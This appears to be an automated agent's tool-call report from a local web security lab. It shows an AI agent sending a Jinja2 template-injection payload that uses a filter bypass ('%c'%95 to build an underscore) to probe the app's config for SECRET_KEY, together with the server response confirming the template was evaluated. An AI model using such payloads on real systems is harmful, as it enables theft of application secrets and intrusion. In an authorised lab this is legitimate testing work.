# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-15
- **Identifier**: percent_c_underscore_config_ke
- **Call ID**: 3JDSvxIeamXhdgowrSRqhIYksz2

## Parameters

Parameter generation took **26.77s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "percent_c_underscore_config_key_match",
  "params": {
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "keyword": "49",
    "method": "GET",
    "query-params": "principal={%set u='%c'%95%}{%for k in config%}{%if k == u+'SECRET'+u+'KEY'%}{%print(1)%}{%endif%}{%endfor%}{%print(7*7)%}&payment=212.47&term=60",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10,
    "url": "http://127.0.0.1:32848/total_loan_payments"
  },
  "call_expectations": "~5s; 若输出149则%c%95成功构造下划线且config键匹配SECRET_KEY；若输出49则%c格式在Jinja2中不可用，需换构造方式"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: "49"
method: GET
query-params: principal={%set u='%c'%95%}{%for k in config%}{%if k == u+'SECRET'+u+'KEY'%}{%print(1)%}{%endif%}{%endfor%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (499 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25for+k+in+config%25%7D%7B%25if+k+%3D%3D+u%2B%27SECRET%27%2Bu%2B%27KEY%27%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 301ns, connect: 283.153µs, server: 12.841985ms, total: 13.634078ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-1976373557.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:26:51 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: 49
[info] keyword match:
   9 | Content-Length: 133
  10 | 
  11 | 
  12 >         { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                                     ^~~                                                                                          
  13 |         

``````````

## STDERR

(empty)
